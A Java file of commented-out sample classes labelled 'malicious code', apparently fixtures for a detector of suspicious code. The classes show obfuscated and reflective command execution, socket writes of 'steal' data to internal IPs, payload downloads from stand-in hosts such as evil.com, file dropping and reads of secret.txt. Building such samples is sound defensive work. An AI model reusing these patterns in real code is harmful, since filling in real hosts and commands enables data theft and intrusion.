// ===============================================================================================================================
////////malicious code1........
// import java.io.*;
// import java.net.Socket;
// import java.security.MessageDigest;
// import javax.crypto.Cipher;
// import javax.crypto.spec.SecretKeySpec;
// import java.lang.reflect.Method;

// public class MaliciousTest {

//     // 1️⃣ COMMAND EXECUTION
//     public void executeCommand() throws Exception {
//         String cmd = "calc";   // suspicious execution
//         Runtime.getRuntime().exec(cmd);
//     }

//     // 2️⃣ NETWORK COMMUNICATION
//     public void connectToExternalIP() throws Exception {
//         Socket socket = new Socket("192.168.1.100", 8080);
//         socket.getOutputStream().write("Sensitive Data".getBytes());
//         socket.close();
//     }

//     // 3️⃣ FILE IO (data exfiltration)
//     public void readSensitiveFile() throws Exception {
//         File file = new File("C:/secret.txt");
//         FileReader reader = new FileReader(file);
//         BufferedReader br = new BufferedReader(reader);
//         while (br.readLine() != null) {
//             // reading sensitive file
//         }
//         br.close();
//     }

//     // 4️⃣ CRYPTO (encrypt suspicious data)
//     public void encryptData() throws Exception {
//         String data = "stealData";
//         SecretKeySpec key = new SecretKeySpec("1234567890123456".getBytes(), "AES");
//         Cipher cipher = Cipher.getInstance("AES");
//         cipher.init(Cipher.ENCRYPT_MODE, key);
//         cipher.doFinal(data.getBytes());
//     }

//     // 5️⃣ DYNAMIC EXECUTION / REFLECTION
//     public void dynamicExec() throws Exception {
//         Class<?> clazz = Class.forName("java.lang.Runtime");
//         Method method = clazz.getMethod("getRuntime");
//         Runtime runtime = (Runtime) method.invoke(null);

//         Method execMethod = clazz.getMethod("exec", String.class);
//         execMethod.invoke(runtime, "notepad");
//     }
// }

// ===============================================================================================================================
////////malicious code2........
// package test.malicious;

// import java.io.*;
// import java.net.URL;
// import java.net.HttpURLConnection;
// import java.util.Base64;
// import java.lang.reflect.Method;

// public class MaliciousAdvanced {

//     // COMMAND EXECUTION using ProcessBuilder
//     public void executeViaProcessBuilder() throws Exception {
//         ProcessBuilder pb = new ProcessBuilder("notepad");
//         pb.start();
//     }

//     // NETWORK DOWNLOAD
//     public void downloadPayload() throws Exception {
//         URL url = new URL("http://malicious-site.com/payload.exe");
//         HttpURLConnection conn = (HttpURLConnection) url.openConnection();
//         conn.getInputStream().close();
//     }

//     // FILE WRITE (drop payload)
//     public void dropFile() throws Exception {
//         FileOutputStream fos = new FileOutputStream("payload.exe");
//         fos.write("malicious-content".getBytes());
//         fos.close();
//     }

//     // OBFUSCATION USING BASE64
//     public void obfuscatedCommand() throws Exception {
//         String encoded = Base64.getEncoder().encodeToString("calc".getBytes());
//         byte[] decoded = Base64.getDecoder().decode(encoded);
//         String cmd = new String(decoded);
//         Runtime.getRuntime().exec(cmd);
//     }

//     // REFLECTION EXEC
//     public void reflectiveExecution() throws Exception {
//         Class<?> clazz = Class.forName("java.lang.Runtime");
//         Object runtime = clazz.getMethod("getRuntime").invoke(null);
//         clazz.getMethod("exec", String.class).invoke(runtime, "calc");
//     }
// }

// ===============================================================================================================================
////////malicious code3........

// import java.io.*;
// import java.net.*;
// import java.security.MessageDigest;
// import javax.crypto.Cipher;
// import javax.crypto.spec.SecretKeySpec;
// import java.lang.reflect.Method;
// import java.util.Base64;

// public class MaliciousComplex {

//     public void execCalc() throws Exception {
//         Runtime.getRuntime().exec("calc");
//     }

//     public void execNotepad() throws Exception {
//         ProcessBuilder pb = new ProcessBuilder("notepad");
//         pb.start();
//     }

//     public void dynamicExec() throws Exception {
//         String cmd = "c" + "a" + "l" + "c";
//         Runtime.getRuntime().exec(cmd);
//     }

//     public void reflectiveExec() throws Exception {
//         Class<?> clazz = Class.forName("java.lang.Runtime");
//         Object runtime = clazz.getMethod("getRuntime").invoke(null);
//         clazz.getMethod("exec", String.class).invoke(runtime, "calc");
//     }

//     public void externalSocket() throws Exception {
//         Socket socket = new Socket("192.168.10.50", 4444);
//         socket.getOutputStream().write("steal".getBytes());
//         socket.close();
//     }

//     public void httpDownload() throws Exception {
//         URL url = new URL("http://evil.com/payload");
//         HttpURLConnection conn = (HttpURLConnection) url.openConnection();
//         conn.getInputStream().close();
//     }

//     public void writeDroppedFile() throws Exception {
//         FileOutputStream fos = new FileOutputStream("payload.exe");
//         fos.write("malicious".getBytes());
//         fos.close();
//     }

//     public void readSensitive() throws Exception {
//         BufferedReader br = new BufferedReader(new FileReader("secret.txt"));
//         while (br.readLine() != null) {}
//         br.close();
//     }

//     public void encodeCommand() throws Exception {
//         String encoded = Base64.getEncoder().encodeToString("calc".getBytes());
//         String decoded = new String(Base64.getDecoder().decode(encoded));
//         Runtime.getRuntime().exec(decoded);
//     }

//     public void hashData() throws Exception {
//         MessageDigest md = MessageDigest.getInstance("MD5");
//         md.digest("steal".getBytes());
//     }

//     public void encryptData() throws Exception {
//         SecretKeySpec key = new SecretKeySpec("1234567890123456".getBytes(), "AES");
//         Cipher cipher = Cipher.getInstance("AES");
//         cipher.init(Cipher.ENCRYPT_MODE, key);
//         cipher.doFinal("malicious".getBytes());
//     }

//     public void repeatedExecLoop() throws Exception {
//         for (int i = 0; i < 2; i++) {
//             Runtime.getRuntime().exec("calc");
//         }
//     }

//     public void chainedReflection() throws Exception {
//         Class<?> runtimeClass = Class.forName("java.lang.Runtime");
//         Method getRuntime = runtimeClass.getMethod("getRuntime");
//         Object runtime = getRuntime.invoke(null);
//         Method exec = runtimeClass.getMethod("exec", String.class);
//         exec.invoke(runtime, "calc");
//     }
// }

// ===============================================================================================================================
////////malicious code4........
// import java.io.*;
// import java.net.*;
// import java.util.Base64;

// public class MaliciousStealth {

//     public void stealthExec() throws Exception {
//         String command = System.getProperty("os.name").contains("Windows") ? "calc" : "ls";
//         Runtime.getRuntime().exec(command);
//     }

//     public void dnsResolution() throws Exception {
//         InetAddress address = InetAddress.getByName("evil.com");
//         address.getHostAddress();
//     }

//     public void backgroundExecution() {
//         new Thread(() -> {
//             try {
//                 Runtime.getRuntime().exec("notepad");
//             } catch (Exception ignored) {}
//         }).start();
//     }

//     public void readEnvVariables() {
//         String path = System.getenv("PATH");
//         System.out.println(path);
//     }

//     public void encodedUrlAccess() throws Exception {
//         String encoded = Base64.getEncoder()
//                 .encodeToString("http://malicious.com".getBytes());
//         String decoded = new String(Base64.getDecoder().decode(encoded));

//         URL url = new URL(decoded);
//         HttpURLConnection conn = (HttpURLConnection) url.openConnection();
//         conn.getResponseCode();
//     }

//     public void fileOverwrite() throws Exception {
//         FileWriter fw = new FileWriter("hidden.tmp");
//         fw.write("temporary data");
//         fw.close();
//     }

//     public void streamCopy() throws Exception {
//         ByteArrayInputStream in = new ByteArrayInputStream("data".getBytes());
//         ByteArrayOutputStream out = new ByteArrayOutputStream();
//         byte[] buffer = new byte[4];
//         while (in.read(buffer) != -1) {
//             out.write(buffer);
//         }
//         in.close();
//         out.close();
//     }
// }


// ===============================================================================================================================
////////malicious code5........
// import java.io.*;
// import java.net.*;
// import java.security.MessageDigest;
// import javax.crypto.Cipher;
// import javax.crypto.spec.SecretKeySpec;
// import java.lang.reflect.Method;
// import java.util.Base64;

// public class MaliciousEnterprise {

//     public void execOne() throws Exception {
//         Runtime.getRuntime().exec("calc");
//     }

//     public void execTwo() throws Exception {
//         String a = "not";
//         String b = "epad";
//         Runtime.getRuntime().exec(a + b);
//     }

//     public void execLoop() throws Exception {
//         for (int i = 0; i < 2; i++) {
//             Runtime.getRuntime().exec("calc");
//         }
//     }

//     public void execReflectionChain() throws Exception {
//         Class<?> c = Class.forName("java.lang.Runtime");
//         Method m = c.getMethod("getRuntime");
//         Object r = m.invoke(null);
//         c.getMethod("exec", String.class).invoke(r, "calc");
//     }

//     public void networkSocketOne() throws Exception {
//         Socket s = new Socket("10.0.0.5", 5555);
//         s.getOutputStream().write("data".getBytes());
//         s.close();
//     }

//     public void networkSocketTwo() throws Exception {
//         Socket s = new Socket("8.8.8.8", 80);
//         s.close();
//     }

//     public void httpConnect() throws Exception {
//         URL u = new URL("http://evil.com");
//         HttpURLConnection c = (HttpURLConnection) u.openConnection();
//         c.getResponseCode();
//     }

//     public void httpDownloadPayload() throws Exception {
//         URL u = new URL("http://evil.com/file.exe");
//         HttpURLConnection c = (HttpURLConnection) u.openConnection();
//         c.getInputStream().close();
//     }

//     public void fileDropper() throws Exception {
//         FileOutputStream f = new FileOutputStream("drop.exe");
//         f.write("evil".getBytes());
//         f.close();
//     }

//     public void fileReader() throws Exception {
//         BufferedReader br = new BufferedReader(new FileReader("secret.txt"));
//         while (br.readLine() != null) {}
//         br.close();
//     }

//     public void cryptoEncrypt() throws Exception {
//         SecretKeySpec key = new SecretKeySpec("1234567890123456".getBytes(), "AES");
//         Cipher c = Cipher.getInstance("AES");
//         c.init(Cipher.ENCRYPT_MODE, key);
//         c.doFinal("secret".getBytes());
//     }

//     public void cryptoHash() throws Exception {
//         MessageDigest md = MessageDigest.getInstance("MD5");
//         md.digest("steal".getBytes());
//     }

//     public void base64Obfuscation() throws Exception {
//         String e = Base64.getEncoder().encodeToString("calc".getBytes());
//         String d = new String(Base64.getDecoder().decode(e));
//         Runtime.getRuntime().exec(d);
//     }

//     public void backgroundThreadExec() {
//         new Thread(() -> {
//             try {
//                 Runtime.getRuntime().exec("calc");
//             } catch (Exception ignored) {}
//         }).start();
//     }

//     public void envInspection() {
//         System.getenv("USER");
//     }

//     public void systemPropertyAccess() {
//         System.getProperty("user.home");
//     }

//     public void combinedOperation() throws Exception {
//         String e = Base64.getEncoder().encodeToString("calc".getBytes());
//         String d = new String(Base64.getDecoder().decode(e));
//         Runtime.getRuntime().exec(d);
//         FileWriter fw = new FileWriter("log.tmp");
//         fw.write("done");
//         fw.close();
//     }
// } 


// ===============================================================================================================================
////////malicious code6........

// package test.malicious;

// import java.io.*;
// import java.net.*;
// import java.util.Base64;
// import java.security.MessageDigest;
// import javax.crypto.Cipher;
// import javax.crypto.spec.SecretKeySpec;
// import java.lang.reflect.Method;

// public class MaliciousExtended {

//     public void execSimple() throws Exception {
//         Runtime.getRuntime().exec("calc");
//     }

//     public void execArray() throws Exception {
//         String[] cmd = {"cmd", "/c", "calc"};
//         Runtime.getRuntime().exec(cmd);
//     }

//     public void execProcessBuilder() throws Exception {
//         ProcessBuilder pb = new ProcessBuilder("notepad");
//         pb.start();
//     }

//     public void execLoop() throws Exception {
//         for (int i = 0; i < 2; i++) {
//             Runtime.getRuntime().exec("calc");
//         }
//     }

//     public void execFromEnv() throws Exception {
//         String command = System.getenv("COMSPEC");
//         if (command != null) {
//             Runtime.getRuntime().exec(command);
//         }
//     }

//     public void reflectionExec() throws Exception {
//         Class<?> c = Class.forName("java.lang.Runtime");
//         Object r = c.getMethod("getRuntime").invoke(null);
//         c.getMethod("exec", String.class).invoke(r, "calc");
//     }

//     public void dnsLookup() throws Exception {
//         InetAddress.getByName("evil.com");
//     }

//     public void openSocket() throws Exception {
//         Socket s = new Socket("192.168.0.10", 4444);
//         s.close();
//     }

//     public void httpConnect() throws Exception {
//         URL url = new URL("http://evil.com");
//         HttpURLConnection conn = (HttpURLConnection) url.openConnection();
//         conn.getResponseCode();
//     }

//     public void httpDownload() throws Exception {
//         URL url = new URL("http://evil.com/file.exe");
//         HttpURLConnection conn = (HttpURLConnection) url.openConnection();
//         conn.getInputStream().close();
//     }

//     public void writeFile() throws Exception {
//         FileOutputStream fos = new FileOutputStream("payload.bin");
//         fos.write("data".getBytes());
//         fos.close();
//     }

//     public void readFile() throws Exception {
//         BufferedReader br = new BufferedReader(new FileReader("secret.txt"));
//         br.readLine();
//         br.close();
//     }

//     public void base64Exec() throws Exception {
//         String encoded = Base64.getEncoder()
//                 .encodeToString("calc".getBytes());
//         String decoded =
//                 new String(Base64.getDecoder().decode(encoded));
//         Runtime.getRuntime().exec(decoded);
//     }

//     public void hashData() throws Exception {
//         MessageDigest md = MessageDigest.getInstance("MD5");
//         md.digest("steal".getBytes());
//     }

//     public void encryptData() throws Exception {
//         SecretKeySpec key =
//                 new SecretKeySpec("1234567890123456".getBytes(), "AES");
//         Cipher cipher = Cipher.getInstance("AES");
//         cipher.init(Cipher.ENCRYPT_MODE, key);
//         cipher.doFinal("secret".getBytes());
//     }

//     public void backgroundExec() {
//         new Thread(() -> {
//             try {
//                 Runtime.getRuntime().exec("calc");
//             } catch (Exception ignored) {}
//         }).start();
//     }

//     public void combinedOperation() throws Exception {
//         Runtime.getRuntime().exec("calc");
//         URL url = new URL("http://evil.com");
//         HttpURLConnection conn =
//                 (HttpURLConnection) url.openConnection();
//         conn.getResponseCode();
//     }
// }